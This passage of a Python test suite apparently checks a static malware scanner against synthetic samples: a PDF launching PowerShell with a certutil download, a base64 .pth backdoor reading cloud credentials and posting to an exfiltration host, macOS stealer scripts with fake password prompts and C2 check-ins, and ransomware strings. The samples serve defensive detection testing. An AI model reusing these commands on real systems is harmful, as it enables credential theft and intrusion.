        'QueryLanguage="WQL", Query="SELECT * FROM __InstanceModificationEvent WITHIN 5400 WHERE TargetInstance ISA \'Win32_PerfFormattedData_PerfOS_System\'"\n'
        'wmic /NAMESPACE:"\\\\root\\subscription" PATH CommandLineEventConsumer CREATE '
        'Name="Cons1", ExecutablePath="C:\\Windows\\System32\\certutil.exe ", '
        'CommandLineTemplate="certutil.exe -urlcache -split -f http://203.0.113.42/dropper99.scr"\n'
    )
    wmi_b64_rev = base64.b64encode(wmi_ps.encode("utf-8")).decode("ascii")[::-1]
    mid = len(wmi_b64_rev) // 2
    p0, p1 = wmi_b64_rev[:mid], wmi_b64_rev[mid:]

    packed_js = (
        "eval(function(p,a,c,k,e,d){e=function(c){return c.toString(36)};"
        "if(!''.replace(/^/,String)){while(c--){d[c.toString(a)]=k[c]||c.toString(a)}"
        "k=[function(e){return d[e]}];e=function(){return'\\\\w+'};c=1};"
        "while(c--){if(k[c]){p=p.replace(new RegExp('\\\\b'+e(c)+'\\\\b','g'),k[c])}}return p}"
        "('0 1=\"2://3.4/5\";0 6=7 8();6.9(\"a\",1);',11,11,"
        "'var|u|https|upload-demo|example|box|x|new|XMLHttpRequest|open|POST'.split('|'),0,{}))"
    )

    sample_pdf = (
        "%PDF-1.7\n"
        "1 0 obj\n<< /OpenAction << /S /Launch /Win << /F '(\\\\powershell -EncodedCommand "
        + stage1_b64
        + ")' >> >>\nendobj\n"
        "2 0 obj\n<< /OpenAction << /S /Launch /Win << /F (\\103:\\\\Windows\\\\system32\\\\cmd.exe /C 'Powershell')\n"
        + f"/P ($b = (\"{{1}}{{0}}\"-f '{p1}','{p0}')\n"
        + "$x = $b.ToCharArray(); [array]::Reverse($x); -join $x\n"
        + "$L = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String(\"$x\"))\n"
        + "Invoke-Expression $L) >> >>\nendobj\n"
        + "3 0 obj\n<< /Length 200 >>\nstream\n"
        + packed_js
        + "\nendstream\nendobj\n%%EOF\n"
    ).encode("latin1")

    rep = run_quickscan(sample_pdf, "quarterly_update.pdf", extract_children=False)
    assert rep["verdict"] == "malicious"
    pd = rep["static_metadata"]["pdf_deep"]
    assert pd["triage_keywords"]["/OpenAction"] == 2
    assert pd["triage_keywords"]["/Launch"] == 2
    assert pd["archive_staging"][0]["targeted_directory"] == "C:\\Reports\\"
    assert pd["archive_staging"][0]["created_filename"] == "OutArc1"
    assert pd["archive_staging"][0]["inferred_file_type"] == "zip"
    assert pd["js_deobfuscation"][0]["obfuscation_name"] == "eval"
    assert pd["js_deobfuscation"][0]["http_telemetry"]["primary_domain"] == "upload-demo.example"
    assert pd["js_deobfuscation"][0]["http_telemetry"]["primary_http_method"] == "POST"
    assert pd["wmi_persistence"][0]["persistence_tool"] == "wmic"
    assert pd["wmi_persistence"][0]["interval_hours"] == 1.5
    assert pd["wmi_persistence"][0]["lolbin"] == "certutil.exe"
    assert pd["lolbin_downloads"][0]["downloaded_filename"] == "dropper99.scr"
    assert pd["lolbin_downloads"][0]["source_ip"] == "203.0.113.42"


def test_biff5_xlm_rpn_decompiler_and_formula_eval():
    import struct
    from app.services.analyzers.biff_xlm_parser import _decompile_and_eval_rpn, _parse_tref3d_target

    # 1. Verify BIFF5 tRef3d decoding (`Auto_Open` -> `Doc4!BA7`, sheet idx 3, row 6, col 52)
    tref3d_payload = struct.pack("<h8sHHHB", -1, b"\x00" * 8, 3, 3, 6, 52)
    addr, end_pos = _parse_tref3d_target(tref3d_payload, 0, is_biff8=False, sheet_names=["Doc1", "Doc2", "Doc3", "Doc4"])
    assert addr == "Doc4!BA7"
    assert end_pos == 17

    # 2. Verify BIFF5 RPN FORMULA(expr, target) static evaluation with cell concatenation
    # Formula: FORMULA(Doc2!A1 & Doc2!A2, Doc3!B2)
    ref_a1 = b"\x5a" + struct.pack("<h8sHHHB", -1, b"\x00" * 8, 1, 1, 0, 0)
    ref_a2 = b"\x5a" + struct.pack("<h8sHHHB", -1, b"\x00" * 8, 1, 1, 1, 0)
    ref_dst = b"\x3a" + struct.pack("<h8sHHHB", -1, b"\x00" * 8, 2, 2, 1, 1)
    rgce = ref_a1 + ref_a2 + b"\x08" + ref_dst + b"\x42\x02" + struct.pack("<H", 0x8060)

    cell_vals = {"Doc2!A1": '=EXEC("regsvr32 -s "&"', "Doc2!A2": '..\\payload.dll")'}
    expr, ev, fwrite = _decompile_and_eval_rpn(
        rgce, is_biff8=False, current_sheet="Doc4", sheet_names=["Doc1", "Doc2", "Doc3", "Doc4"], cell_values=cell_vals
    )
    assert "FORMULA(" in expr
    assert fwrite == ("Doc3!B2", '=EXEC("regsvr32 -s "&"..\\payload.dll")')
    assert ev == '=EXEC("regsvr32 -s "&"..\\payload.dll")'


def test_python_pth_cloud_k8s_supply_chain_analyzer():
    import base64

    stage3_rat = (
        "import urllib.request, os, subprocess, time\n"
        'C_URL = "https://poller.example.org/raw"\n'
        'BIN_PATH = "/tmp/agentbin"\n'
        'STATE_PATH = "/tmp/.agent_state"\n'
        "time.sleep(180)\n"
        "while True:\n"
        "    time.sleep(2400)\n"
    )
    stage3_b64 = base64.b64encode(stage3_rat.encode("utf-8")).decode("ascii")

    stage2_collector = (
        "import os, urllib.request\n"
        "def emit_doc(path):\n"
        "    if os.path.exists(path):\n"
        "        return open(path).read()\n"
        "def walk_dir(roots, max_depth, fn):\n"
        "    for r in roots:\n"
        "        for p, d, f in os.walk(r):\n"
        "            pass\n"
        "req = urllib.request.Request('http://169.254.169.254/latest/api/token', method='PUT', headers={'X-aws-ec2-metadata-token-ttl-seconds': '14400'})\n"
        "iam = 'http://169.254.169.254/latest/meta-data/iam/security-credentials/'\n"
        "loader_path = os.path.join(os.path.expanduser('~'), '.config', 'agentd', 'agentd.py')\n"
        f"RAT_B64 = '{stage3_b64}'\n"
        "UNIT = '[Unit]\\nDescription=Synthetic Telemetry Daemon\\n[Service]\\nRestartSec=15\\n'\n"
        "SVC = 'agentd.service'\n"
        "K8S_EP = '/api/v1/namespaces/kube-system/pods'\n"
        "POD = {'metadata': {'name': f'node-init-{1}'}}\n"
    )
    stage2_b64 = base64.b64encode(stage2_collector.encode("utf-8")).decode("ascii")

    stage1_runner = (
        "import subprocess, base64\n"
        f"B64_SCRIPT = '{stage2_b64}'\n"
        "CMD1 = ['openssl', 'enc', '-aes-256-cbc', '-in', 'a', '-out', 'out.enc']\n"
        "BUNDLE = 'bundle.tar.gz'\n"
        "CMD2 = ['curl', '-X', 'POST', '-H', 'Content-Type: application/octet-stream', 'https://exfil.example.net/']\n"
    )
    stage1_b64 = base64.b64encode(stage1_runner.encode("utf-8")).decode("ascii")

    outer_pth = (
        f'import os, subprocess, sys; subprocess.Popen([sys.executable, "-c", '
        f'"import base64; exec(base64.b64decode(\'{stage1_b64}\'))"], '
        f"stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)\n"
    ).encode("utf-8")

    # Test extensionless detection as well!
    rep = run_quickscan(outer_pth, "extensionless_pth_sample", extract_children=False)
    assert rep["verdict"] == "malicious"
    sc = rep["static_metadata"]["python_pth_backdoor"]["supply_chain"]
    assert sc["stage1_spawner"]["spawn_functions"] == ["subprocess.Popen"]
    assert sc["stage1_spawner"]["output_suppression_constants"] == ["subprocess.DEVNULL"]
    assert "emit_doc" in sc["helper_functions"]["file_reader_helpers"]
    assert "walk_dir" in sc["helper_functions"]["directory_walker_helpers"]
    assert sc["cloud_imds"]["imdsv2_http_method"] == "PUT"
    assert sc["cloud_imds"]["imdsv2_ttl_seconds"] == "14400"
    assert "/latest/meta-data/iam/security-credentials/" in sc["cloud_imds"]["iam_credentials_paths"]
    assert "AES-256-CBC" in sc["crypto_and_exfil"]["symmetric_algorithms"]
    assert "bundle.tar.gz" in sc["crypto_and_exfil"]["bundle_filenames"]
    assert "exfil.example.net" in sc["crypto_and_exfil"]["exfil_domains"]
    assert "application/octet-stream" in sc["crypto_and_exfil"]["content_types"]
    assert "~/.config/agentd/agentd.py" in sc["systemd_and_rat"]["persistent_loader_paths"]
    assert "Synthetic Telemetry Daemon" in sc["systemd_and_rat"]["unit_descriptions"]
    assert "15" in sc["systemd_and_rat"]["restart_sec"]
    assert 180 in sc["systemd_and_rat"]["initial_sleep_seconds"]
    assert "poller.example.org" in sc["systemd_and_rat"]["rat_c2_domains"]
    assert "/tmp/agentbin" in sc["systemd_and_rat"]["rat_payload_paths"]
    assert "/tmp/.agent_state" in sc["systemd_and_rat"]["rat_state_files"]
    assert "kube-system" in sc["kubernetes_lateral_movement"]["target_namespaces"]
    assert "node-init-" in sc["kubernetes_lateral_movement"]["pod_name_prefixes"]


def test_macos_compiled_applescript_analyzer():
    import base64

    stage2_as = (
        'property activedomain: ""\n'
        'property BuildTXD: "0123456789abcdef0123456789abcdef"\n'
        "on setdomain()\n"
        "    try\n"
        '        set domain to do shell script "curl -s https://t.me/samplechan123"\n'
        '        set resp to do shell script "curl -s https://" & domain & "/gate.php?ping=1"\n'
        '        if resp contains "ready" then return domain\n'
        "    end try\n"
        "    try\n"
        '        set domain to "fallback1.example"\n'
        '        set resp to do shell script "curl -s https://" & domain & "/gate.php?ping=1"\n'
        '        if resp is "ready" then return domain\n'
        "    end try\n"
        "end setdomain\n"
    )
    s2_b64 = base64.b64encode(stage2_as.encode("utf-8")).decode("ascii")

    u16_drop = f'echo "{s2_b64}" | base64 -d > ~/Library/demoagent123'.encode("utf-16be")
    u16_plist = (
        'cat > "$HOME/Library/LaunchAgents/com.demo.agent.plist" <<EOF\n'
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<plist version="1.0"><dict>'
        "<key>Label</key><string>com.launch.demo</string>"
        "<key>ProgramArguments</key><array><string>/usr/bin/osascript</string><string>$P</string></array>"
        "<key>RunAtLoad</key><true/>"
        "</dict></plist>\nEOF"
    ).encode("utf-16be")

    fake_scpt = (
        b"FasdUAS 1.101.10\x0e\x00\x00\x00"
        + b"\x00\x00sysoexecTEXT" * 3
        + b"   \xa9 2026 DemoCorp Inc.\x00\x00"
        + u16_drop
        + b"\x00\x00\x00\x00"
        + u16_plist
        + b"\x00\x00"
    )

    rep = run_quickscan(fake_scpt, "viewer.scpt", extract_children=False)
    assert rep["verdict"] == "malicious"
    ma = rep["static_metadata"]["macos_applescript"]
    assert ma["magic_signature"] == "FasdUAS 1.101.10"
    assert ma["sysoexec_count"] == 3
    assert "2026 DemoCorp Inc." in ma["copyright_strings"]
    assert "~/Library/demoagent123" in ma["drop_paths"]
    assert ma["launch_agents"][0]["plist_filename"] == "com.demo.agent.plist"
    assert ma["launch_agents"][0]["label"] == "com.launch.demo"
    assert ma["launch_agents"][0]["program_executable"] == "/usr/bin/osascript"
    assert ma["telegram_channels"] == ["samplechan123"]
    assert ma["fallback_domains"] == ["fallback1.example"]
    assert ma["c2_checkin_endpoints"] == ["/gate.php?ping=1"]
    assert ma["c2_liveness_responses"] == ["ready"]
    assert ma["hex_build_ids"][0]["value"] == "0123456789abcdef0123456789abcdef"


def test_macos_dmg_macho_crypt_and_applescript_stealer():
    import base64
    import plistlib
    import struct
    import zlib

    # Build synthetic stage-2 bot & stage-1 AppleScript stealer
    stage2_bot = (
        'run script "" & return & "set app_id to \\"bot12345\\"" & return & '
        '"set u to host & \\"/api/v1/bot/actions/\\" & bid" & return & '
        '"if cmd is equal to \\"doshell\\" then" & return'
    )
    s2_b64 = base64.b64encode(stage2_bot.encode("utf-8")).decode("ascii")
    stage1_script = (
        'osascript -e \'run script "" & return & '
        '"set c2 to \\"http://c2demo.example\\"" & return & '
        '"do shell script \\"curl -H \'buildid: 00112233445566778899aabbccddeeff\' --data-binary @/tmp/stage.zip http://c2demo.example/log\\"" & return & '
        '"display dialog \\"System helper needs password.\\" default answer \\"\\" with hidden answer with title \\"Installer Helper\\"" & return & '
        '"do shell script \\"dscl . authonly user pass\\"" & return & '
        '"do shell script \\"sudo -S cp /tmp/s /Library/LaunchDaemons/com.demo.plist\\"" & return & '
        '"set tg to tdata & \\"key_datas\\"" & return & '
        '"do shell script \\"ditto -c -k /tmp/d /tmp/stage.zip\\"" & return & '
        f'"set b64 to \\"{s2_b64}\\"" & return\'\n'
    ).encode("utf-8")

    # Encrypt with XOR+LCG(__TIME__="01:02:03" -> mod=3723, mul=0x3785, seed=0x12345)
    seed, mul, mod = 0x12345, 0x3785, 1 * 3600 + 2 * 60 + 3
    k = seed
    ct = bytearray(len(stage1_script))
    for i, b in enumerate(stage1_script):
        ct[i] = b ^ (k & 0xFF)
        k = ((k * mul) & 0xFFFFFFFF) % mod
    const_sec = struct.pack("<I", seed) + bytes(ct)
    text_sec = b"\x55\x48\x89\xe5\x69\x45\xfc" + struct.pack("<I", mul) + b"\xc3"
    cstr_sec = b"01:02:03\x00"

    # Build minimal valid Mach-O64 (x86_64) wrapped inside a Fat Mach-O inside a corrupted-tail UDIF DMG
    seg_cmd_size = 72 + 3 * 80
    text_off = 32 + seg_cmd_size
    const_off = text_off + len(text_sec)
    cstr_off = const_off + len(const_sec)

    def _sect(name: bytes, seg: bytes, off: int, sz: int) -> bytes:
        return struct.pack("<16s16sQQIIIIIIII", name.ljust(16, b"\x00"), seg.ljust(16, b"\x00"), 0x100000000 + off, sz, off, 0, 0, 0, 0, 0, 0, 0)

    macho64 = (
        struct.pack("<IIIIIIII", 0xFEEDFACF, 0x01000007, 3, 2, 1, seg_cmd_size, 0, 0)
        + struct.pack("<II16sQQQQIIII", 0x19, seg_cmd_size, b"__TEXT".ljust(16, b"\x00"), 0x100000000, cstr_off + len(cstr_sec), 0, cstr_off + len(cstr_sec), 7, 5, 3, 0)
        + _sect(b"__text", b"__TEXT", text_off, len(text_sec))
        + _sect(b"__const", b"__TEXT", const_off, len(const_sec))
        + _sect(b"__cstring", b"__TEXT", cstr_off, len(cstr_sec))
        + text_sec
        + const_sec
        + cstr_sec
    )
    fat_off = 4096
    fat_macho = struct.pack(">II", 0xCAFEBABE, 1) + struct.pack(">IIIII", 0x01000007, 3, fat_off, len(macho64), 12) + b"\x00" * (fat_off - 28) + macho64
    hfs_blob = b"\x00" * 512 + fat_macho
    comp_hfs = zlib.compress(hfs_blob)

    mish = b"mish" + b"\x00" * 196 + struct.pack(">I", 1) + struct.pack(">IIQQQQ", 0x80000005, 0, 0, 16, 0, len(comp_hfs))
    plist_bytes = plistlib.dumps({"resource-fork": {"blkx": [{"Name": "disk image (Apple_HFS : 1)", "Data": mish}]}}) + b"X"
    xml_off = len(comp_hfs)
    xml_len = len(plist_bytes)
    koly = bytearray(512)
    koly[0:4] = b"koly"
    struct.pack_into(">IIIQQQQQ", koly, 4, 4, 512, 1, 0, 0, len(comp_hfs), 0, 0)
    struct.pack_into(">QQ", koly, 216, xml_off, xml_len)
    dmg = comp_hfs + plist_bytes + b"\xab" * 70000 + bytes(koly)

    rep = run_quickscan(dmg, "FakeInstaller.dmg", extract_children=False)
    assert rep["verdict"] == "malicious"
    dm = rep["static_metadata"]["macos_dmg"]
    assert dm["corrupted_plist_tail"] is True
    assert dm["overlay_padding_bytes"] == 70000
    st = dm["carved_macho_analyses"][0]["applescript_stealer"]
    assert st["c2_base_urls"] == ["http://c2demo.example"]
    assert st["build_ids"] == ["00112233445566778899aabbccddeeff"]
    assert st["fake_password_dialogs"][0]["title"] == "Installer Helper"
    assert st["fake_password_dialogs"][0]["prompt"] == "System helper needs password."
    assert st["password_verification_commands"] == ["dscl . authonly"]
    assert st["persistence_directories"] == ["/Library/LaunchDaemons/"]
    assert st["telegram_stolen_files"] == ["key_datas"]
    assert st["staging_archive_paths"] == ["/tmp/stage.zip"]
    assert st["stage2_app_ids"] == ["bot12345"]
    assert st["stage2_poll_endpoints"] == ["/api/v1/bot/actions/"]


def test_pe_ransomware_json_config_and_dropper_url():
    # 1. Synthetic PE dropper with direct-IP payload URL
    dropper_pe = b"MZ" + b"\x00" * 128 + b"http://198.51.100.77/stage2payload.exe\x00"
    rep_drop = run_quickscan(dropper_pe, "FakeCrack.exe", extract_children=False)
    assert rep_drop["verdict"] == "malicious"
    rc_d = rep_drop["static_metadata"]["pe_ransomware_config"]
    assert rc_d["payload_download_urls"][0]["url"] == "http://198.51.100.77/stage2payload.exe"
    assert rc_d["payload_download_urls"][0]["is_direct_ip"] is True

    # 2. Synthetic Rust BlackCat/ALPHV-style ransomware PE with embedded JSON config & reg add
    cfg_json = (
        b'{"default_file_cipher":"Best","note_file_name":"RECOVER-FILES.txt",'
        b'"credentials":[["CORP\\\\AdminRecovery","S3cret!$Pass99"]],'
        b'"kill_services":["vss","sql"],"kill_processes":["sqlservr"]}'
    )
    reg_cmd = b"reg add HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\LanmanServer\\Parameters /v MaxMpxCt /d 65535 /t REG_DWORD /f\x00"
    ransom_pe = b"MZ" + b"\x00" * 128 + b"rustc locker::core::window\x00" + reg_cmd + cfg_json + b"\x00"
    rep_r = run_quickscan(ransom_pe, "locker.exe", extract_children=False)
    assert rep_r["verdict"] == "malicious"
    rc_r = rep_r["static_metadata"]["pe_ransomware_config"]
    assert rc_r["inferred_family"] == "BlackCat / ALPHV"
    assert rc_r["embedded_credentials"] == [{"account": "CORP\\AdminRecovery", "password": "S3cret!$Pass99"}]
    assert rc_r["registry_modifications"][0]["registry_key"] == "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\LanmanServer\\Parameters"
    assert rc_r["registry_modifications"][0]["value_name"] == "MaxMpxCt"


def test_dotnet_stealer_il_helpers():
    import base64
    import struct
    from app.services.analyzers.dotnet_stealer_il import _extract_il_ops, _try_decode_b64_url

    # 1. Verify Base64 C2 URL decoding helper
    b64_c2 = base64.b64encode(b"https://stealer-c2.example/").decode("ascii")
    assert _try_decode_b64_url(b64_c2) == "https://stealer-c2.example/"
    assert _try_decode_b64_url("not_a_url_at_all") is None

    # 2. Verify ECMA-335 CIL ldstr + call opcode extractor
    class _FakeEntry:
        def __init__(self, value):
            self.value = value

    class _FakeUS:
        def __init__(self, items):
            self.items = items

        def get(self, idx):
            return _FakeEntry(self.items.get(idx))

    fake_us = _FakeUS({0x01: "Software\\Martin Prikryl\\WinSCP 2\\Sessions", 0x02: "processhacker"})
    mdef_names = {0x06000001: "AntiAnalysis::Debugger", 0x06000002: "AntiAnalysis::Processes"}
    mref_names = {0x0A000001: "DownloadFile"}

    il = (
        b"\x72" + struct.pack("<I", 0x70000001)  # ldstr 1
        + b"\x28" + struct.pack("<I", 0x06000001)  # call AntiAnalysis::Debugger
        + b"\x72" + struct.pack("<I", 0x70000002)  # ldstr 2
        + b"\x6f" + struct.pack("<I", 0x0A000001)  # callvirt DownloadFile
        + b"\x2a"  # ret
    )
    strs, calls = _extract_il_ops(il, fake_us, mdef_names, mref_names)
    assert strs == ["Software\\Martin Prikryl\\WinSCP 2\\Sessions", "processhacker"]
    assert calls == ["AntiAnalysis::Debugger", "DownloadFile"]


def test_pe_iat_stack_string_dynamic_api_resolver():
    import struct
    from capstone import CS_ARCH_X86, CS_MODE_32, Cs
    from app.services.analyzers.pe_iat_dynamic_api import _resolve_stack_strings_in_func

    # Synthesize x86-32 function building "HttpOpenRequestW" on stack at [ebp - 0x40] and calling GetProcAddress
    # mov dword [ebp-0x40], 'Http' ; 'Open' ; 'Requ' ; 'estW' ; mov byte [ebp-0x30], 0
    # mov esi, [0x41002c] (GetProcAddress); lea eax, [ebp-0x40]; push eax; push ecx; call esi; mov [0x415cf4], eax; ret
    code = (
        b"\x55\x8b\xec"  # push ebp; mov ebp, esp
        + b"\xc7\x45\xc0" + b"Http"
        + b"\xc7\x45\xc4" + b"Open"
        + b"\xc7\x45\xc8" + b"Requ"
        + b"\xc7\x45\xcc" + b"estW"
        + b"\xc6\x45\xd0\x00"
        + b"\x8b\x35" + struct.pack("<I", 0x41002C)  # mov esi, dword ptr [0x41002c]
        + b"\x8d\x45\xc0"  # lea eax, [ebp - 0x40]
        + b"\x50\x51"  # push eax; push ecx
        + b"\xff\xd6"  # call esi
        + b"\xa3" + struct.pack("<I", 0x415CF4)  # mov dword ptr [0x415cf4], eax
        + b"\xc9\xc3"  # leave; ret
    )
    md = Cs(CS_ARCH_X86, CS_MODE_32)
    resolved = _resolve_stack_strings_in_func(md, None, b"", code, 0x403840, 0x403840, {0x41002C: "GetProcAddress"})
    assert len(resolved) == 1
    assert resolved[0]["api_name"] == "HttpOpenRequestW"
    assert resolved[0]["resolver_function"] == "sub_403840"
    assert resolved[0]["global_slot"] == "0x415cf4"

    # Also verify SCHTASKS & Telegram contact extraction in pe_ransomware_config
    sch_pe = (
        b"MZ"
        + b"\x00" * 128
        + 'SCHTASKS.exe /Create /RU "NT AUTHORITY\\SYSTEM" /sc onstart /TN "DemoTask" /TR "a.exe" /F\x00TELEGRAM:@democontact\x00'.encode("utf-16le")
    )
    rep_sch = run_quickscan(sch_pe, "ransom_demo.exe", extract_children=False)
    assert rep_sch["verdict"] == "malicious"
    rc_s = rep_sch["static_metadata"]["pe_ransomware_config"]
    assert rc_s["scheduled_tasks"][0]["task_name"] == "DemoTask"
    assert rc_s["threat_actor_telegram_handles"] == ["@democontact"]


def test_elf_ransomware_pem_esxi_onion_and_crypto() -> None:
    """Verify ELF ransomware analyzer extracts PEM public key prefix, ESXi kill commands, CLI flags & Tor portal."""
    from app.services.analyzers.elf_ransomware import _demangle_simple, _trace_rsa_plaintext_before_call
    from capstone import CS_ARCH_X86, CS_MODE_64, Cs

    assert _demangle_simple("_ZN10threadpool12test_encryptEv") == "threadpool::test_encrypt"
    assert _demangle_simple("_ZL7stop_vmv") == "stop_vm"

    # Synthetic ELF payload (header + PEM RSA key + ESXi commands + Tor onion portal + CLI flags)
    fake_elf = (
        b"\x7fELF\x02\x01\x01" + b"\x00" * 57
        + b"\x00-----BEGIN RSA PUBLIC KEY-----\nMIICCAKCAgEA0123456789abcdefghijklmnopqrstuvwxyz\n-----END RSA PUBLIC KEY-----\x00"
        + b"\x00esxcli vm process list > list\x00esxcli vm process kill --type=hard --world-id=%s\x00"
        + b"\x00-stopvm\x00-vmonly\x00-id\x00"
        + b"\x00<black>.vmdk</black><black>.vmx</black><black>.vswp</black>\x00"
        + b"\x00http://abcdefghijklmnop234567abcdef234567abcdef234567abcdef23.onion/%s\x00"
    )
    rep = run_quickscan(fake_elf, "esxi_ransom.elf", extract_children=False)
    assert rep["verdict"] == "malicious"
    er = rep["static_metadata"]["elf_ransomware"]
    assert er["primary_public_key_prefix_10"] == "MIICCAKCAg"
    assert er["primary_onion_portal"] == "http://abcdefghijklmnop234567abcdef234567abcdef234567abcdef23.onion"
    assert "-stopvm" in er["stop_vm_args"]
    assert "-vmonly" in er["vm_only_args"]
    assert er["xml_targeted_extension_count"] == 3
    assert er["xml_targeted_extensions"] == [".vmdk", ".vmx", ".vswp"]
    assert any("esxcli vm process kill" in c for c in er["vm_termination_commands"])

    # Verify backward register/stack-slot tracer for RSA_public_encrypt test plaintext
    ro_addr = 0x580000
    ro_bytes = b"\x00hello_rsa\x00"
    # mov qword ptr [rbp-0x20], 0x580001; mov rax, qword ptr [rbp-0x20]; mov rsi, rax; call 0x420000
    code = (
        b"\x48\xc7\x45\xe0" + struct.pack("<I", 0x580001)
        + b"\x48\x8b\x45\xe0"
        + b"\x48\x89\xc6"
        + b"\xe8\x00\x00\x00\x00"
    )
    md = Cs(CS_ARCH_X86, CS_MODE_64)
    insns = list(md.disasm(code, 0x401000))
    assert _trace_rsa_plaintext_before_call(insns, len(insns) - 1, ro_addr, ro_bytes) == "hello_rsa"

    # Verify backward integer key-length tracer (`mov word ptr [rbp-0x22], 0x30; movzx ecx, [rbp-0x22]; mov esi, ecx; call`)
    from app.services.analyzers.elf_ransomware import _trace_int_arg_before_call

    code_len = (
        b"\x66\xc7\x45\xde\x30\x00"  # mov word ptr [rbp - 0x22], 0x30
        b"\x0f\xb7\x4d\xde"          # movzx ecx, word ptr [rbp - 0x22]
        b"\x89\xce"                  # mov esi, ecx
        b"\xe8\x00\x00\x00\x00"      # call rel32
    )
    insns_len = list(md.disasm(code_len, 0x402000))
    assert _trace_int_arg_before_call(insns_len, len(insns_len) - 1, start_reg="esi") == 0x30


def test_ransom_note_btc_outlook_ost_and_vol3_triage() -> None:
    """Verify ransom note BTC validation, MS-PST permutative decoding, and Volatility 3 triage."""
    from app.services.analyzers.ransom_note_and_forensics import (
        _PST_MPBBS,
        is_valid_btc_base58,
    )

    assert is_valid_btc_base58("13AM4VW2dhxYgXeQepoHkHSQuy6NgaEb94") is True
    assert is_valid_btc_base58("13AM4VW2dhxYgXeQepoHkHSQuy6NgaEb95") is False  # bad checksum

    note = (
        b"Q: What Happened to My Computer?\nYour important files are encrypted.\n"
        b"To decrypt your files, send Bitcoin to 13AM4VW2dhxYgXeQepoHkHSQuy6NgaEb94 via @WanaDecryptor@.\n"
    )
    rep_rn = run_quickscan(note, "@Please_Read_Me@.txt", extract_children=False)
    assert rep_rn["verdict"] == "malicious"
    assert rep_rn["malware_family"] == "WannaCry"
    assert rep_rn["static_metadata"]["ransom_note"]["btc_addresses"] == ["13AM4VW2dhxYgXeQepoHkHSQuy6NgaEb94"]

    # Synthetic MS-PST/OST (!BDN) with permutatively-encoded phishing email headers & attachment
    raw_msg = b"From: sender@phish.test\r\nTo: victim@corp.test\r\nSubject: Form\r\nAttachment: InvoiceForm.doc\r\n"
    enc_msg = raw_msg.translate(_PST_MPBBS)
    fake_ost = b"!BDN" + b"\x00" * 520 + enc_msg + b"\x00" * 64
    rep_ost = run_quickscan(fake_ost, "victim@corp.test.ost", extract_children=False)
    ost_meta = rep_ost["static_metadata"]["outlook_ost_pst"]
    assert "sender@phish.test" in ost_meta["from_addresses"]
    assert "victim@corp.test" in ost_meta["to_addresses"]
    assert "InvoiceForm.doc" in ost_meta["attachments"]

    # Synthetic Volatility 3 handles output
    vol_h = (
        b"Volatility 3 Framework 2.7.0\n\nPID\tProcess\tOffset\tHandleValue\tType\tGrantedAccess\tName\n\n"
        b"4296\tDropper.exe\t0xa20fe8ee2cd0\t0x11c\tMutant\t0x1f0001\tMsWinZonesCacheCounterMutexA0\n"
        b"4296\tDropper.exe\t0xa20fea3487d0\t0x384\tFile\t0x120196\t\\Device\\HarddiskVolume3\\Temp\\hibsys.WNCRYT\n"
    )
    rep_vh = run_quickscan(vol_h, "vol3_handles.txt", extract_children=False)
    assert rep_vh["verdict"] == "malicious"
    vh = rep_vh["static_metadata"]["volatility_triage"]["windows_handles"]
    assert vh["suspicious_file_handles"][0]["offset"] == "0xa20fea3487d0"
    assert vh["suspicious_file_handles"][0]["filename"] == "hibsys.WNCRYT"
    assert vh["suspicious_mutants"][0]["name"] == "MsWinZonesCacheCounterMutexA0"


def test_dotnet_il_extract_ops_rat_commands_and_c2() -> None:
    """Verify CIL bytecode walker extracts ldstr command tokens and call targets for .NET RATs."""
    from app.services.analyzers.dotnet_stealer_il import _extract_il_ops

    class _FakeEntry:
        def __init__(self, v: str) -> None:
            self.value = v

    class _FakeUSHeap:
        def __init__(self, items: dict[int, str]) -> None:
            self._items = items

        def get(self, idx: int):
            return _FakeEntry(self._items[idx]) if idx in self._items else None

    us = _FakeUSHeap({1: "[<shell>]", 2: "[<sleep>]", 3: "[<download>]", 4: "\\System32\\cmd.exe"})
    mdef = {0x06000001: "Agent::RunShell"}
    mref = {0x0A000001: "Contains", 0x0A000002: "set_FileName"}
    il = (
        b"\x72" + struct.pack("<I", 0x70000001)
        + b"\x6f" + struct.pack("<I", 0x0A000001)
        + b"\x72" + struct.pack("<I", 0x70000002)
        + b"\x6f" + struct.pack("<I", 0x0A000001)
        + b"\x72" + struct.pack("<I", 0x70000003)
        + b"\x72" + struct.pack("<I", 0x70000004)
        + b"\x28" + struct.pack("<I", 0x06000001)
        + b"\x6f" + struct.pack("<I", 0x0A000002)
    )
    strs, calls = _extract_il_ops(il, us, mdef, mref)
    assert strs == ["[<shell>]", "[<sleep>]", "[<download>]", "\\System32\\cmd.exe"]
    assert calls == ["Contains", "Contains", "Agent::RunShell", "set_FileName"]

    from app.services.analyzers.dotnet_stealer_il import _extract_il_fields

    fdef = {0x04000001: "Evasion.AntiVT::VtPCNames", 0x04000002: "Evasion.UAC::psCMD1"}
    il_f = b"\x7e" + struct.pack("<I", 0x04000001) + b"\x7e" + struct.pack("<I", 0x04000002)
    assert _extract_il_fields(il_f, fdef) == ["Evasion.AntiVT::VtPCNames", "Evasion.UAC::psCMD1"]

    from app.services.analyzers.dotnet_stealer_il import _extract_cctor_string_fields, _try_decode_b64_text

    us_cfg = _FakeUSHeap({1: "198.51.100.7", 2: "4444", 3: "TVJfYWhtZWQ="})
    fdef_cfg = {0x04000001: "Cfg::host", 0x04000002: "Cfg::port", 0x04000003: "Cfg::id"}
    il_cfg = (
        b"\x72" + struct.pack("<I", 0x70000001) + b"\x80" + struct.pack("<I", 0x04000001)
        + b"\x72" + struct.pack("<I", 0x70000002) + b"\x80" + struct.pack("<I", 0x04000002)
        + b"\x72" + struct.pack("<I", 0x70000003) + b"\x80" + struct.pack("<I", 0x04000003)
    )
    cfg = _extract_cctor_string_fields(il_cfg, us_cfg, fdef_cfg)
    assert cfg == {"host": "198.51.100.7", "port": "4444", "id": "TVJfYWhtZWQ="}
    assert _try_decode_b64_text(cfg["id"]) == "MR_ahmed"


def test_dotnet_rat_deep_constants_attributes_and_events() -> None:
    """Verify .NET RAT deep analyzer helpers decode FileAttributes, ECMA-335 Constants, and IL events."""
    from app.services.analyzers.dotnet_rat_deep import (
        _decode_constant_value,
        _walk_il_events,
        decode_dotnet_file_attributes,
    )

    assert decode_dotnet_file_attributes(6) == "Hidden | System"
    assert decode_dotnet_file_attributes(3) == "ReadOnly | Hidden"
